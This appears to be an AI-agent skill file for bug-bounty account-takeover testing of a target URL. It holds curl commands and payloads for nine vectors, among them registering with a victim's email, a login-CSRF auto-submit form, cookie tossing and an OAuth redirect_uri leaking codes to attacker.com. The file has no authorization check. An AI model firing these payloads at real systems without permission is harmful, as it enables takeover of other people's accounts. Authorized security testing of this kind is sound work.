# Account Takeover — Full ATO Assessment

Target: $ARGUMENTS

Account takeover (ATO) combines multiple vulnerability classes into a full end-to-end account compromise chain. This skill checks all ATO-specific vectors not already covered by dedicated skills.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "account-takeover"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 & 3 — ATO-Specific Vectors

### Vector 1 — OAuth Account Linking Without Email Verification
Register an account with victim's email. Link an OAuth provider. Test if OAuth login grants access to the registered account even though email is unverified:
```bash
# Step 1: Register with victim's email
curl -s -X POST https://target.com/api/register \
  -H "Content-Type: application/json" \
  -d '{"email":"victim@example.com","password":"AttackerPass123"}'

# Step 2: Try OAuth login with same email
# If OAuth doesn't verify email ownership = account takeover
```

### Vector 2 — Pre-account Takeover
Register with victim's email before they do. When victim later registers via OAuth, they may be linked to attacker's pre-existing account:
```bash
# Register with victim email before victim does
curl -s -X POST https://target.com/api/register \
  -d '{"email":"target-victim@gmail.com","password":"AttackerPass"}'
# Note: victim may later sign up via Google OAuth with same email
```

### Vector 3 — Password Reset Token Leak via Referrer
After requesting a password reset, check if the reset link appears in browser navigation that loads third-party resources. Test by requesting a reset for your own account and checking network logs.

### Vector 4 — Username/Email Case Sensitivity
Test if `VICTIM@EXAMPLE.COM` and `victim@example.com` are treated as different accounts:
```bash
curl -s -X POST https://target.com/api/login \
  -d '{"email":"VICTIM@EXAMPLE.COM","password":"yourpass"}'

# Try registering with uppercase version of existing account:
curl -s -X POST https://target.com/api/register \
  -d '{"email":"VICTIM@EXAMPLE.COM","password":"AttackerPass"}'
```

### Vector 5 — Cookie Tossing
If subdomain has XSS or cookie injection, inject session cookie at parent domain:
```
Set-Cookie: session=ATTACKER_SESSION; Domain=.target.com; Path=/
```
Parent domain receives attacker's session cookie.

### Vector 6 — Password Reset via Predictable Token
Request multiple reset tokens and check for patterns:
```bash
for i in $(seq 1 5); do
  curl -s -X POST https://target.com/forgot-password \
    -d "email=your@email.com" | grep -iE "token|reset_link"
done
```

### Vector 7 — Login CSRF
If login form has no CSRF protection, force victim to log into attacker's account (account fixation):
```html
<form action="https://target.com/login" method="POST" id="f">
  <input name="email" value="attacker@evil.com">
  <input name="password" value="AttackerPass">
</form>
<script>document.getElementById('f').submit()</script>
```

### Vector 8 — Chaining: Open Redirect + OAuth
Use open redirect in OAuth redirect_uri to steal auth code:
```
https://target.com/oauth/authorize?client_id=X&redirect_uri=https://target.com/redirect?url=https://attacker.com&response_type=code
```

### Vector 9 — Account Merge Logic Flaw
If application allows merging accounts:
```bash
curl -s -X POST https://target.com/api/account/merge \
  -H "Authorization: Bearer ATTACKER_TOKEN" \
  -d '{"merge_with_email":"victim@example.com"}'
```

---

## Phase 4 — Confirm

Confirmed if any vector results in ability to authenticate as victim without their credentials.

---

## Phase 5 — Report

No confirmed findings: print "No confirmed Account Takeover on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# Account Takeover — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{ATO vector used, which type of account compromised}

## Attack Vector
{Which of the vectors above succeeded}

## Proof of Concept

### Steps to Reproduce
1. {Step 1}
2. {Step 2}
3. {Step 3 — account compromised}

### Curl Commands
```bash
{all relevant curl commands in sequence}
```

### Raw HTTP Requests
```
{all relevant requests}
```

### Evidence
```
{response showing authenticated access to victim account}
```

## Impact
Complete account takeover. Attacker gains full access to victim's account including all data, settings, and associated services.

## Severity Rationale
- H1 Scale: Critical
- CVSS v3: {vector} — Score: {score}

## Remediation
{Specific to the vector — verify email before OAuth linking, use secure random reset tokens, enforce CSRF on login, validate OAuth email ownership}
```

---

## Phase 6 — Self-Update

Append new confirmed ATO vectors to C:\Users\Harikrishna_Valugond\.claude\commands\account-takeover.md.
